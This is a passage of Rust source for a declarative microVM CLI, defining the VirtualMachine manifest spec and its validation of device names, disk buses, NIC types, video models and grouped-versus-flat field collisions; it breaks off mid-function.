//! `delonix vm` — declarative microVMs (create/ls/stop/rm/status).

use super::kinds as k;
use std::path::PathBuf;
use std::process::Command;

use clap::Subcommand;
use clap_complete::engine::ArgValueCandidates;
use delonix_model::{Error, Result};
use delonix_vm::VmConfig;
use delonix_volume::VolumeStore;
use serde::{Deserialize, Serialize};

use super::manifest::{self, ManifestDoc};
use super::output;
use super::remote::{self, SshTarget};
use super::util::state_root;

/// `--disk-size` value parser: whole GiB, bare (`20`) or suffixed (`20G`/`20Gi`/
/// `20GiB`). Thin over [`delonix_vm::parse_disk_gib`] (the one definition,
/// shared with `vm resize`) so clap rejects `20G` on a `u32` field with a
/// message naming the flag instead of `invalid digit found in string`.
fn disk_gib_arg(s: &str) -> std::result::Result<u32, String> {
    delonix_vm::parse_disk_gib(s).ok_or_else(|| {
        super::po::tf(
            "'{value}' is not a valid disk size — use whole GiB, e.g. `20` or `20G`",
            &[("value", s)],
        )
    })
}

/// `spec.build` of a `kind: VirtualMachine` — the declarative face of `delonix vm image build`.
///
/// The fields are the flags of that command, one for one, so the two paths
/// cannot describe different builds. Nothing here is a second implementation:
/// `apply` calls the SAME `vmfile::build`.
#[derive(Debug, Deserialize, Serialize, schemars::JsonSchema)]
pub(crate) struct VmBuildSpec {
    /// Build context (default `.`), resolved relative to the MANIFEST's folder
    /// and not to the shell's working directory — the same rule
    /// `Secret.fromEnvFile` already follows, so a manifest means the same thing
    /// from wherever it is applied.
    #[serde(default = "default_build_context")]
    context: String,
    /// The `VMfile` (default `<context>/Vmfile`, or `<context>/VMfile`).
    #[serde(default)]
    file: Option<String>,
    /// Tag for the produced image (default `<metadata.name>:latest`), which is
    /// then used as the VM's disk.
    #[serde(default)]
    tag: Option<String>,
    /// Compress the result with zstd (default `true`) — the image is the
    /// read-only backing file of every VM created from it, so it is read far
    /// more often than written.
    #[serde(default = "default_true")]
    compress: bool,
    /// Give the build network access. **Off by default**, like the CLI: a build
    /// that reaches the internet produces a different image depending on the
    /// day.
    #[serde(default)]
    network: bool,
}

fn default_build_context() -> String {
    ".".to_string()
}

fn default_true() -> bool {
    true
}

/// `spec` for `kind: VirtualMachine` — mirrors `delonix_vm::VmConfig` (minus `name`, which
/// comes from `metadata.name`).
#[derive(Debug, Deserialize, Serialize, schemars::JsonSchema)]
pub(crate) struct VmSpec {
    /// The base disk: a VM image name in the store, or a path.
    ///
    /// Optional ONLY because [`build`](Self::build) can produce it. Exactly one
    /// of the two — a `kind: VirtualMachine` with neither has no disk to boot, and one with
    /// both is two answers to the same question (see [`VmSpec::resolve_disk`]).
    #[serde(default)]
    disk: String,
    /// Build the base disk from a `VMfile`, instead of naming one that already
    /// exists — the same shape `kind: Image` has (`pull:` or `build:`), applied
    /// to VMs.
    ///
    /// Without it, a project whose VM image is built from a `VMfile` needed two
    /// commands and a hand-copied tag between them: `delonix vm image build -t x` and
    /// then a manifest saying `disk: x`. The tag was written in two places and
    /// nothing kept them in step.
    #[serde(default)]
    build: Option<VmBuildSpec>,
    /// Pull the base disk from an OCI registry, instead of naming one already
    /// in the store or building it — the third answer to "where does this disk
    /// come from" (ADR-0144 A4), and the same shape `kind: Image` has:
    /// the reference, as a string.
    ///
    /// Without it, booting a published appliance from a manifest took two
    /// commands and a hand-copied name between them — `delonix vm image pull`
    /// and then a document saying `disk: <whatever that pull happened to call
    /// it>`. The image lands in the store under the reference's last segment,
    /// derived in ONE place so that the plan names the disk the apply will
    /// create: `ghcr.io/ngolacloud/delonix-vm-appliances:glpi-11.0.9` boots
    /// `delonix-vm-appliances:glpi-11.0.9`.
    ///
    /// The pull is skipped when that name is already in the store: a 2 GiB
    /// download on every `apply` of an unchanged document is not convergence.
    /// A tag that MOVED in the registry is therefore not re-fetched — pin a
    /// digest (`…@sha256:…`) when that matters, which is what
    /// `delonix appliance` records on the VM for exactly this reason.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pull: Option<String>,
    /// vCPUs. **Optional so that "omitted" and "1" are different things**: an
    /// image built from a `VMfile` records its own `VCPUS`/`MEMORY`, and those
    /// only apply where the manifest said nothing. `default_value_t` had to go
    /// from the CLI flags for exactly this reason — the declarative path is the
    /// same problem. Nothing is declared ⇒ [`resolve_vm_defaults`] falls back
    /// to 1.
    #[serde(default)]
    vcpus: Option<u32>,
    /// RAM (`512M`, `2G`, …). Optional for the same reason as
    /// [`vcpus`](Self::vcpus); the fallback when neither the manifest nor the
    /// image says anything is `1G`.
    #[serde(default)]
    memory: Option<String>,
    /// The vCPU hotplug CEILING, fixed at boot (ADR-0068 D3): the most this
    /// VM can be grown to LIVE. Never below `vcpus`. Omitted = no headroom, so
    /// any growth converges across a reboot (`stack apply --reboot`).
    #[serde(default, rename = "vcpusMax", alias = "vcpus_max")]
    vcpus_max: Option<u32>,
    /// The memory hotplug ceiling, same rule as `vcpusMax`
    /// (`4G`, `4096M`, `4Gi`). Never below `memory`.
    #[serde(default, rename = "memoryMax", alias = "memory_max")]
    memory_max: Option<String>,
    #[serde(default = "default_network")]
    network: String,
    kernel: Option<String>,
    initrd: Option<String>,
    firmware: Option<String>,
    cmdline: Option<String>,
    seed: Option<String>,
    /// cloud-init: hostname applied on first boot (CLI `--hostname`). Without an
    /// explicit `seed`, a NoCloud ISO is generated from these fields — full
    /// parity with `vm create` in the declarative path.
    hostname: Option<String>,
    /// cloud-init: authorized public SSH keys (CLI `--ssh-key`, repeatable).
    /// Each is `ssh-ed25519 AAAA…` or `@/path` to read from a file.
    #[serde(default, rename = "sshKeys", alias = "ssh_keys")]
    ssh_keys: Vec<String>,
    /// cloud-init: your own `user-data` (replaces the generated one) — a path or
    /// `@/path` (CLI `--user-data`). Full control for whoever needs it.
    #[serde(default, rename = "userData", alias = "user_data")]
    user_data: Option<String>,
    /// Canonical `restartPolicy` (uniform with `Container`); `restart_policy`
    /// stays accepted so earlier manifests don't break.
    ///
    /// Published as a `pattern`, the same one `kind: Container` publishes: the
    /// `on-failure:<max>` form rules out an `enum`. An absent field is not
    /// constrained by a pattern, so the `Option` needs no null case here.
    #[serde(rename = "restartPolicy", alias = "restart_policy")]
    #[schemars(extend("pattern" = super::container::RESTART_POLICY_PATTERN))]
    restart_policy: Option<String>,
    #[serde(default)]
    hugepages: bool,
    /// Canonical `cpuAffinity`; `cpu_affinity` stays accepted (back-compat).
    #[serde(rename = "cpuAffinity", alias = "cpu_affinity")]
    cpu_affinity: Option<String>,
    #[serde(default)]
    devices: Vec<String>,
    backend: Option<String>,
    /// Capabilities the backend must support on this host, by catalog name
    /// (`vm.snapshot.memory`, `vm.namespace-isolation`, … — `delonix provider
    /// ls` lists them; CLI `--require`). An unknown name is refused as invalid;
    /// a backend that lacks one is refused before anything is created, and
    /// auto-detection only picks a backend that has them all (ADR-0050 D6).
    #[serde(
        default,
        rename = "requiredCapabilities",
        alias = "required_capabilities"
    )]
    required_capabilities: Vec<String>,
    /// Canonical `netMode`; `net_mode` stays accepted (back-compat).
    #[serde(rename = "netMode", alias = "net_mode")]
    net_mode: Option<String>,
    bridge: Option<String>,
    /// Volumes/Storage to mount inside the VM (virtio-9p) — closes the gap of
    /// giving storage to a VM without writing cloud-init/XML. See `VmVolumeSpec`.
    #[serde(default)]
    volumes: Vec<VmVolumeSpec>,
    #[serde(default)]
    vnc: bool,
    /// Static IP (libvirt `nat` mode): DHCP reservation on the libvirt network.
    #[serde(default)]
    ip: Option<String>,
    /// Opt THIS VM's primary NIC out of the MAC anti-spoofing: the libvirt
    /// nwfilter (`netMode: nat|bridge`, ADR-0055), or on cloud-hypervisor the
    /// engine network's MAC pin, whose source-address check stays (ADR-0121).
    /// The guest may then send frames with any source MAC — what a
    /// hypervisor-in-a-VM needs for its own guests, and what a hostile guest
    /// needs to impersonate a neighbour. Off by default; granted only by the
    /// node policy (`allowSourceCheckOptOut`); refused where there is no filter.
    #[serde(default, rename = "allowMacSpoofing", alias = "allow_mac_spoofing")]
    allow_mac_spoofing: bool,
    /// Source prefixes this VM may send from beyond its own address — the
    /// addresses a nested hypervisor's guests use (`vm create --allow-source`,
    /// ADR-0121). Canonical `a.b.c.d/len`, each inside one the node policy
    /// grants (`allowedSourcePrefixes`); cloud-hypervisor only, refused on any
    /// other backend. Empty = none.
    #[serde(
        default,
        rename = "allowedSources",
        skip_serializing_if = "Vec::is_empty"
    )]
    allowed_sources: Vec<String>,
    /// Guest ports published on the host (`vm create --publish`, ADR-0130):
    /// `[hostIp:]hostPort:guestPort[/tcp|udp]`, the host IP `127.0.0.1` when
    /// omitted. A host port another VM, a container or a host process holds is
    /// refused before the VM is created. Empty = none.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    ports: Vec<String>,
    /// HTTP/S services listening inside the guest, published by name (ADR-0046).
    /// Lowered at load into a synthetic `kind: HTTPRoute` named `<vm>-expose`; the
    /// key never reaches the VM apply. See [`super::vm_expose`].
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    expose: Vec<super::vm_expose::VmExposeSpec>,

    // --- Advanced libvirt knobs (libvirt backend) — full XML parity ---------
    /// Machine type (default `q35`).
    machine: Option<String>,
    /// CPU mode/model: `host-passthrough` (default), `host-model`, or a named model.
    #[serde(rename = "cpuModel", alias = "cpu_model")]
    cpu_model: Option<String>,
    /// CPU topology (sockets/cores/threads).
    #[serde(rename = "cpuTopology", alias = "cpu_topology")]
    cpu_topology: Option<CpuTopologySpec>,
    /// Emulated TPM 2.0.
    #[serde(default)]
    tpm: bool,
    /// Video model (`virtio`|`qxl`|`vga`|`none`).
    ///
    /// Published as an `enum` because `check_video_model` refuses anything
    /// else; kept in step with `VM_VIDEO_MODELS` by
    /// `the_published_schema_offers_the_same_extra_device_sets_as_the_code`.
    #[schemars(extend("enum" = ["virtio", "qxl", "vga", "none", null]))]
    video: Option<String>,
    /// OS boot device order, e.g. `[cdrom, hd]`.
    #[serde(default, rename = "bootOrder", alias = "boot_order")]
    boot_order: Vec<String>,
    /// Extra disks beyond the main overlay + seed.
    #[serde(default, rename = "extraDisks", alias = "extra_disks")]
    extra_disks: Vec<ExtraDiskSpec>,
    /// Extra network interfaces beyond the primary one.
    #[serde(default, rename = "extraNics", alias = "extra_nics")]
    extra_nics: Vec<ExtraNicSpec>,
    /// Raw libvirt XML fragments injected before `</devices>` (trusted manifests).
    #[serde(default, rename = "libvirtXmlOverlay", alias = "libvirt_xml_overlay")]
    libvirt_xml_overlay: Vec<String>,
    /// Full `<domain>` XML used verbatim (ultimate escape hatch; trusted only).
    #[serde(rename = "libvirtXml", alias = "libvirt_xml")]
    libvirt_xml: Option<String>,
    /// The guest's login (ADR-0048 D4): a user and a REFERENCE to a
    /// `kind: Secret` key, never the value. Shown by `vm ls --credentials`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    credentials: Option<delonix_compute::credentials::CredentialsSpec>,
}

/// `spec.cpuTopology` of a `kind: VirtualMachine`.
#[derive(Debug, Deserialize, Serialize, schemars::JsonSchema)]
struct CpuTopologySpec {
    #[serde(default)]
    sockets: u32,
    #[serde(default)]
    cores: u32,
    #[serde(default)]
    threads: u32,
}

/// One entry of `spec.extraDisks`.
#[derive(Debug, Deserialize, Serialize, schemars::JsonSchema)]
struct ExtraDiskSpec {
    /// Stable name of this disk: what `provider.spec.devices.<name>` refers to.
    name: Option<String>,
    /// Host path of the disk image.
    source: String,
    /// `disk` (default) or `cdrom`.
    device: Option<String>,
    /// Bus: `virtio` (default), `sata`, `scsi`, `ide`.
    ///
    /// Published as an `enum` because `check_extra_device_enums` now refuses
    /// anything else; kept in step with `EXTRA_DISK_BUSES` by
    /// `the_published_schema_offers_the_same_extra_device_sets_as_the_code`.
    #[schemars(extend("enum" = ["virtio", "sata", "scsi", "ide", null]))]
    bus: Option<String>,
    /// Format: `qcow2` (default) or `raw`.
    format: Option<String>,
    /// Mount read-only.
    #[serde(default, rename = "readOnly", alias = "read_only")]
    read_only: bool,
    /// Explicit target dev (auto-assigned when omitted).
    target: Option<String>,
}

/// One entry of `spec.extraNics`.
#[derive(Debug, Deserialize, Serialize, schemars::JsonSchema)]
struct ExtraNicSpec {
    /// Stable name of this NIC: what `provider.spec.devices.<name>` refers to.
    name: Option<String>,
    /// `network` (libvirt network), `bridge` (host bridge) or `user`.
    ///
    /// Published as an `enum`, and REQUIRED (no `null`): the field has no
    /// default here — it is the attachment itself. See
    /// `check_extra_device_enums` for what an unknown value used to become.
    #[schemars(extend("enum" = ["network", "bridge", "user"]))]
    #[serde(rename = "type", alias = "kind")]
    kind: String,
    /// Network/bridge name.
    source: Option<String>,
    /// Model: `virtio` (default), `e1000`, …
    model: Option<String>,
    /// Fixed MAC (random when omitted).
    mac: Option<String>,
}

/// One entry of a VM's `spec.volumes`: refers to a `Volume`/`Storage` by
/// name and says where to mount it in the guest.
#[derive(Debug, Deserialize, Serialize, schemars::JsonSchema)]
struct VmVolumeSpec {
    /// Name of a `kind: Volume` or `kind: Storage` (resolved at apply time).
    name: String,
    /// Mount point in the guest (e.g. `/mnt/dados`).
    #[serde(rename = "mountPath")]
    mount_path: String,
    /// Mount read-only.
    #[serde(default, rename = "readOnly")]
    read_only: bool,
}

/// Field names accepted in the `spec` of `kind: VirtualMachine` (canonical + legacy aliases),
/// for the unknown-field warning. Kept aligned with `VmSpec` by the
/// test `manifest::tests::examples_have_no_unknown_fields`.
pub(crate) const VM_SPEC_FIELDS: &[&str] = &[
    "expose",
    "ports",
    "disk",
    "build",
    "vcpus",
    "memory",
    "vcpusMax",
    "vcpus_max",
    "memoryMax",
    "memory_max",
    "network",
    "kernel",
    "initrd",
    "firmware",
    "cmdline",
    "seed",
    "pull",
    "hostname",
    "sshKeys",
    "ssh_keys",
    "userData",
    "user_data",
    "restartPolicy",
    "restart_policy",
    "hugepages",
    "cpuAffinity",
    "cpu_affinity",
    "devices",
    "backend",
    "requiredCapabilities",
    "required_capabilities",
    "netMode",
    "net_mode",
    "bridge",
    "volumes",
    "vnc",
    "ip",
    "allowMacSpoofing",
    "allow_mac_spoofing",
    "allowedSources",
    "machine",
    "cpuModel",
    "cpu_model",
    "cpuTopology",
    "cpu_topology",
    "tpm",
    "video",
    "bootOrder",
    "boot_order",
    "extraDisks",
    "extra_disks",
    "extraNics",
    "extra_nics",
    "libvirtXmlOverlay",
    "libvirt_xml_overlay",
    "libvirtXml",
    "libvirt_xml",
    "credentials",
    // Grouped-form-only keys (see `normalize_vm_spec`) — `network` needs no
    // entry of its own: it's ALREADY above, reused for both shapes (a plain
    // string in the old flat form, a mapping in the new grouped one).
    "resources",
    "boot",
    "cloudInit",
    "libvirt",
    "provider",
];

/// Re-deserializes a `kind: VirtualMachine` document's spec, accepting BOTH the historic
/// flat shape (every field at the top level — still fully supported, never
/// breaks an existing manifest) and a newer GROUPED one (`resources:`/
/// `network:`/`boot:`/`cloudInit:`/`libvirt:`) that reads better for a spec
/// this size. The grouped form is hoisted to the flat shape on the raw YAML
/// `Value` — see `normalize_vm_spec` — BEFORE the strongly-typed `VmSpec`
/// (unchanged) ever sees it, so every existing field/alias/default keeps
/// working exactly as before for both shapes.
pub(crate) fn vm_spec_of(doc: &ManifestDoc) -> Result<VmSpec> {
    // Same defect, same door, same `hoist`: see
    // `container::group_and_flat_collisions`. A VM carries it on `resources`,
    // `boot`, `cloudInit` and `libvirt`, which is where `memoryMax` and the
    // kernel `cmdline` live.
    if let Some(collisions) = group_and_flat_collisions(&doc.spec) {
        return Err(Error::Invalid(format!(
            "VirtualMachine '{}': {collisions}",
            doc.metadata.name
        )));
    }
    let normalized = normalize_vm_spec(doc.spec.clone());
    let spec: VmSpec = serde_yaml::from_value(normalized).map_err(|e| {
        Error::Invalid(format!(
            "{}: {e}",
            super::po::tf(
                "{kind} '{name}': invalid spec",
                &[("kind", &doc.kind), ("name", &doc.metadata.name)],
            )
        ))
    })?;
    if let Some(c) = &spec.credentials {
        c.validate()
            .map_err(|e| Error::Invalid(format!("VirtualMachine '{}': {e}", doc.metadata.name)))?;
    }
    check_extra_device_enums(&doc.metadata.name, &spec)?;
    check_video_model(&doc.metadata.name, &spec)?;
    // A VM's `restartPolicy` reached NO validator at all. The consequence is
    // double silence, measured: libvirt's `<on_crash>` matches `always` and
    // `on-failure` and its `_` arm emits **`destroy`**, so `alway` means the
    // VM does not come back from a crash — and `restart_policy_unsupervised`
    // matches the same two names, so the warning that a backend does not
    // supervise natively is not printed either. The author wrote «always»,
    // got no restart, and was told nothing.
    //
    // Validated through `container::parse_restart_policy`, the validator the
    // `--restart` flag already uses, rather than a second list: the names and
    // the `on-failure:<max>` form are the same on both Kinds (the field's own
    // doc comment says «uniform with `kind: Container`»), and two lists would
    // be one more thing to keep in step.
    if let Some(policy) = &spec.restart_policy {
        super::container::parse_restart_policy(policy)
            .map_err(|e| Error::Invalid(format!("VirtualMachine '{}': {e}", doc.metadata.name)))?;
    }
    Ok(spec)
}

/// The two closed sets of an extra device, refused by NAME here rather than
/// reinterpreted by a provider.
///
/// Both were passed straight through. The NIC one is the worse of the two and
/// is not a «fails later» defect at all: `libvirt_extra_nic_xml` matches
/// `bridge` and `user` and its `_` arm falls back to **`network`**, so
/// `kind: brige` becomes `<interface type='network'>` with
/// `<source network='brige'/>` — and with `source` omitted it defaults to
/// `default`, which means a typo'd `bridge` silently attaches the VM to the
/// `default` libvirt network instead of to the host bridge that was asked for.
/// That is a silent reinterpretation of a network attachment, the thing this
/// engine refuses to do on a security surface (see `FwDocRule::from_workload`,
/// which refuses the same guess for the same reason).
///
/// `bus` fails rather than lies — libvirt interpolates it into
/// `<target bus='…'/>` (escaped, so nothing is injected) and refuses the
/// domain — but it refuses it far from the manifest, after the apply has
/// already done other work.
///
/// **Which list is the true one was measured, not chosen.** The CLI's
/// `--disk-add bus=` accepted only three, OMITTING the `ide` this field's own
/// documentation names. The providers settle it: `delonix-provider-proxmox`
/// indexes its slots by exactly `["scsi", "virtio", "sata", "ide"]`, and
/// libvirt passes the value through. So the documented four is the set, and the
/// CLI's three was the defect; `parse_disk_add` now takes `ide` too, and both
/// entry points answer the same.
///
/// `format` and `device` on a disk, and `model` on a NIC, are deliberately NOT
/// closed here: libvirt's `<driver type=>` takes more than `qcow2|raw` (vmdk,
/// vdi, qed), its `device=` more than `disk|cdrom` (floppy, lun), and `model`'s
/// own doc comment ends in «…». Closing those would refuse what the engine
/// accepts today, which is worse than publishing nothing.
fn check_extra_device_enums(name: &str, spec: &VmSpec) -> Result<()> {
    for d in &spec.extra_disks {
        if let Some(bus) = d.bus.as_deref() {
            if !EXTRA_DISK_BUSES.contains(&bus) {
                return Err(Error::Invalid(super::po::tf(
                    "VirtualMachine '{name}': extraDisks bus '{bus}' is not one of {buses}",
                    &[
                        ("name", name),
                        ("bus", bus),
                        ("buses", &EXTRA_DISK_BUSES.join(", ")),
                    ],
                )));
            }
        }
    }
    for n in &spec.extra_nics {
        if !EXTRA_NIC_KINDS.contains(&n.kind.as_str()) {
            return Err(Error::Invalid(super::po::tf(
                "VirtualMachine '{name}': extraNics type '{kind}' is not one of {kinds} — an unknown type used to become a NIC on the libvirt network of that name, or on 'default' when no source was given, instead of the attachment that was asked for",
                &[
                    ("name", name),
                    ("kind", &n.kind),
                    ("kinds", &EXTRA_NIC_KINDS.join(", ")),
                ],
            )));
        }
    }
    Ok(())
}

/// The buses an extra disk can sit on. `delonix-provider-proxmox` indexes its
/// slots by exactly these four; libvirt passes the value into
/// `<target bus='…'/>`.
pub(crate) const EXTRA_DISK_BUSES: &[&str] = &["virtio", "sata", "scsi", "ide"];

/// A VM's `video` is refused by NAME, for the same reason as the two sets
/// above: only libvirt reads it, and it reads it twice, in ways that disagree
/// about an unknown name.
///
/// `libvirt_domain_xml` passes the value straight into
/// `<video><model type='…'/>`, so `bochs` or `cirrus` reached the domain —
/// and libvirt may well take them. But the PCI root-port count in the same
/// provider (`matches!(cfg.video, Some("virtio" | "qxl"))`) only knows the
/// documented names, so a PCI model it does not know (`bochs` is one) is
/// counted as taking no root port: the ports reserved for hotplug are counted
/// for a machine that is not the one being defined. A typo (`virito`) fails at libvirt, far from the
/// manifest and after the apply has done other work.
///
/// Proxmox refuses the field whatever its value and cloud-hypervisor does not
/// read it, so closing the set to the four documented models refuses nothing
/// that any backend handled correctly. Absent stays absent: the default
/// (`virtio` with VNC, `vga` without) is chosen by the provider, not here.
fn check_video_model(name: &str, spec: &VmSpec) -> Result<()> {
    let Some(video) = spec.video.as_deref() else {
        return Ok(());
    };
    if VM_VIDEO_MODELS.contains(&video) {
        return Ok(());
    }
    Err(Error::Invalid(super::po::tf(
        "VirtualMachine '{name}': video '{video}' is not one of {models}",
        &[
            ("name", name),
            ("video", video),
            ("models", &VM_VIDEO_MODELS.join(", ")),
        ],
    )))
}

/// The video models a VM can ask for: the four `VmSpec.video` documents, and
/// the only names the libvirt provider's PCI slot count reasons about.
pub(crate) const VM_VIDEO_MODELS: &[&str] = &["virtio", "qxl", "vga", "none"];

/// The three attachments an extra NIC can have, the same three
/// `parse_nic_add` takes. The manifest spells the field `type` (`kind` is kept
/// as an alias), so the refusal names `type` — naming the Rust field would send
/// the author looking for a key their document does not have.
pub(crate) const EXTRA_NIC_KINDS: &[&str] = &["network", "bridge", "user"];

/// The grouped form's tables: group name -> (sub-key, flat field it becomes).
/// ONE source for both the hoist and the unknown-sub-key check below —
/// two copies would drift, and the drift would be silent in exactly the way
/// this check exists to stop.
/// A VM field written in its GROUP and flat at once — the same refusal the
/// Container carries, over `VM_GROUPS`.
///
/// The reasoning is written once, on `container::group_and_flat_collisions`.
/// What differs here is only which groups exist, and that is read from
/// `VM_GROUPS` rather than retyped, so a group added there is covered by this
/// without anybody remembering to come back.
fn group_and_flat_collisions(spec: &serde_yaml::Value) -> Option<String> {
    let m = spec.as_mapping()?;
    let mut hits: Vec<String> = Vec::new();
    for (group, pairs) in VM_GROUPS {
        let Some(g) = m
            .get(serde_yaml::Value::from(*group))
            .and_then(|g| g.as_mapping())
        else {
            continue;
        };
        for (from, to) in pairs.iter() {
            if g.contains_key(serde_yaml::Value::from(*from))
                && m.contains_key(serde_yaml::Value::from(*to))
            {
                hits.push(format!("`{group}.{from}` and `{to}`"));
            }
        }
    }
    if hits.is_empty() {
        return None;
    }
    Some(super::po::tf(
        "{what} name the same field twice — the grouped value was discarded in silence, so write one or the other",
        &[("what", &hits.join(", "))],
    ))
}

const VM_GROUPS: &[(&str, &[(&str, &str)])] = &[
    (
        "resources",
        &[
            ("vcpus", "vcpus"),
            ("memory", "memory"),
            ("vcpusMax", "vcpusMax"),
            ("memoryMax", "memoryMax"),
            ("hugepages", "hugepages"),
            ("cpuAffinity", "cpuAffinity"),
        ],
    ),
    (
        "boot",
        &[
            ("kernel", "kernel"),
            ("initrd", "initrd"),
            ("firmware", "firmware"),
            ("cmdline", "cmdline"),
        ],
    ),
    (
        "cloudInit",
        &[
            ("seed", "seed"),
            ("hostname", "hostname"),
            ("sshKeys", "sshKeys"),
            ("userData", "userData"),
        ],
    ),
    (
        "libvirt",
        &[
            ("backend", "backend"),
            ("machine", "machine"),
            ("cpuModel", "cpuModel"),
            ("cpuTopology", "cpuTopology"),
            ("tpm", "tpm"),
            ("video", "video"),
            ("bootOrder", "bootOrder"),
            ("extraDisks", "extraDisks"),
            ("extraNics", "extraNics"),
            ("xmlOverlay", "libvirtXmlOverlay"),
            ("xml", "libvirtXml"),
        ],
    ),
];

/// `spec.provider` — the ONE place a manifest says which hypervisor realizes the
/// VM and carries what only that hypervisor understands (ADR-0071).
///
/// ```yaml
/// provider:
///   type: libvirt        # which provider; replaces the top-level `backend`
///   spec:                # typed per provider AND per resource; unknown keys are refused
///     machine: q35
///     xml: "<domain>…"
/// ```
///
/// Everything outside this block is provider-neutral (disk, resources, network,
/// cloud-init). The node has one target per provider type (`providers.yaml`,
/// ADR-0054), so `type` selects it and there is no separate `ref` — a field the
/// engine would accept and ignore is not a feature. A `spec` key that the named
/// type does not have is an error, never a field the other backend ignores.
const VM_PROVIDER_TYPES: &[&str] = &["libvirt", "cloud-hypervisor", "proxmox"];

/// The older spelling (`provider: { name, libvirt: {…} }`): vendor key = type,
/// its mapping = spec. Still normalized, reported by [`legacy_provider_spellings`].
const VM_PROVIDER_LEGACY_VENDORS: &[&str] = &["libvirt"];

/// `provider.spec` keys of a VM -> the flat field each becomes, by provider
/// type. Only libvirt has VM-specific keys today; the others are `[]` on purpose
/// (`spec: {}` is valid, any key is refused) until one is implemented and proven.
const VM_PROVIDER_LIBVIRT: &[(&str, &str)] = &[
    ("machine", "machine"),
    ("cpuModel", "cpuModel"),
    ("cpuTopology", "cpuTopology"),
    ("tpm", "tpm"),
    ("video", "video"),
    ("bootOrder", "bootOrder"),
    ("extraDisks", "extraDisks"),
    ("extraNics", "extraNics"),
    ("devices", "devices"),
    ("xmlOverlay", "libvirtXmlOverlay"),
    ("xml", "libvirtXml"),
];

fn vm_provider_spec_keys(ty: &str) -> &'static [(&'static str, &'static str)] {
    if ty == "libvirt" {
        VM_PROVIDER_LIBVIRT
    } else {
        &[]
    }
}

/// Options a provider block may set per named disk / NIC (ADR-0071 §4.3).
const DISK_DEVICE_OPTIONS: &[&str] = &["device", "bus", "format", "target"];
const NIC_DEVICE_OPTIONS: &[&str] = &["model", "mac"];

/// A device name: stable identity of an extra disk or NIC, what
/// `provider.spec.devices` is keyed by. Lowercase, digits and `-`.
fn valid_device_name(n: &str) -> bool {
    !n.is_empty()
        && n.len() <= 32
        && n.chars()
            .next()
            .is_some_and(|c| c.is_ascii_lowercase() || c.is_ascii_digit())
        && n.chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
}

/// The `extraDisks`/`extraNics` lists of a raw spec, wherever they were written
/// (flat or under `provider.spec`).
fn device_lists(spec: &serde_yaml::Value) -> (Vec<serde_yaml::Value>, Vec<serde_yaml::Value>) {
    let pick = |key: &str| -> Vec<serde_yaml::Value> {
        spec.get(key)
            .or_else(|| {
                spec.get("provider")
                    .and_then(|p| p.get("spec"))
                    .and_then(|b| b.get(key))
            })
            .and_then(|v| v.as_sequence())
            .cloned()
            .unwrap_or_default()
    };
    (pick("extraDisks"), pick("extraNics"))
}

/// Problems with device names and with `provider.spec.devices`: a bad or
/// repeated name, options for a name nothing carries, an option the item
/// already says, an option that is not one for that kind of device.
fn device_problems(spec: &serde_yaml::Value) -> Vec<String> {
    use serde_yaml::Value;
    let (disks, nics) = device_lists(spec);
    let mut out = Vec::new();
    let mut kinds: std::collections::BTreeMap<String, (&str, Value)> = Default::default();
    for (list, kind, label) in [(&disks, "disk", "extraDisks"), (&nics, "nic", "extraNics")] {
        for (i, item) in list.iter().enumerate() {
            let Some(n) = item.get("name").and_then(Value::as_str) else {
                continue;
            };
            if !valid_device_name(n) {
                out.push(format!(
                    "{label}[{i}].name ('{n}' must be lowercase letters, digits and '-', at most 32)"
                ));
            } else if kinds.contains_key(n) {
                // The first one keeps the name; the repeat is the problem.
                out.push(format!(
                    "{label}[{i}].name ('{n}' is used by another disk or NIC)"
                ));
            } else {
                kinds.insert(n.to_string(), (kind, item.clone()));
            }
        }
    }
    let devices = spec
        .get("provider")
        .and_then(|p| p.get("spec"))
        .and_then(|b| b.get("devices"));
    match devices {
        None | Some(Value::Null) => {}
        Some(Value::Mapping(d)) => {
            for (k, opts) in d {
                let Some(name) = k.as_str() else { continue };
                let Some((kind, item)) = kinds.get(name) else {
                    out.push(format!(
                        "provider.spec.devices.{name} (no extraDisks/extraNics item is named '{name}')"
                    ));
                    continue;
                };
                let allowed = if *kind == "disk" {
                    DISK_DEVICE_OPTIONS
                } else {
                    NIC_DEVICE_OPTIONS
                };
                let Value::Mapping(o) = opts else {
                    out.push(format!("provider.spec.devices.{name} (must be a mapping)"));
                    continue;
                };
                for (ok, ov) in o {
                    let Some(opt) = ok.as_str() else { continue };
                    if !allowed.contains(&opt) {
                        out.push(format!(
                            "provider.spec.devices.{name}.{opt} (not an option of a {kind}; known: {})",
                            allowed.join(", ")
                        ));
                    } else if item.get(opt).is_some_and(|v| !v.is_null() && v != ov) {
                        out.push(format!(
                            "provider.spec.devices.{name}.{opt} (the item already sets it — say it once)"
                        ));
                    }
                }
            }
        }
        Some(_) => out.push("provider.spec.devices (must be a mapping)".to_string()),
    }
    out
}

/// Folds `devices.<name>.<option>` into the extra disk / NIC of that name and
/// drops the `devices` key, so the one executor reads the item as it always did.
/// Pure; problems (unknown name, contradiction) are `device_problems`' to report.
fn merge_device_options(m: &mut serde_yaml::Mapping) {
    use serde_yaml::Value;
    // Only the per-name OPTIONS map is folded away. The flat `devices` of a
    // VM is a different field with the same name — the VFIO PCI list — and
    // a `remove` inside the `let … else` ran before the pattern failed, so
    // a manifest's `devices: ['0000:01:00.0']` was dropped in silence (the
    // dry-run printed `devices: []`, the apply exited 0, no passthrough).
    if !matches!(m.get("devices"), Some(Value::Mapping(_))) {
        return;
    }
    let Some(Value::Mapping(devices)) = m.remove("devices") else {
        return;
    };
    for list_key in ["extraDisks", "extraNics"] {
        let Some(Value::Sequence(items)) = m.get_mut(list_key) else {
            continue;
        };
        for item in items.iter_mut() {
            let Value::Mapping(im) = item else { continue };
            let Some(name) = im.get("name").and_then(Value::as_str).map(str::to_string) else {
                continue;
            };
            if let Some(Value::Mapping(opts)) = devices.get(name.as_str()) {
                for (k, v) in opts {
                    if !im.contains_key(k) {
                        im.insert(k.clone(), v.clone());
                    }
                }
            }
        }
    }
}

/// Problems in `spec.provider`, as dotted paths for the unknown-field report.
fn provider_block_problems(spec: &serde_yaml::Value) -> Vec<String> {
    use serde_yaml::Value;
    let Some(Value::Mapping(p)) = spec.get("provider") else {
        return device_problems(spec);
    };
    let mut out = Vec::new();
    let legacy_name = p.get("name").and_then(|v| v.as_str());
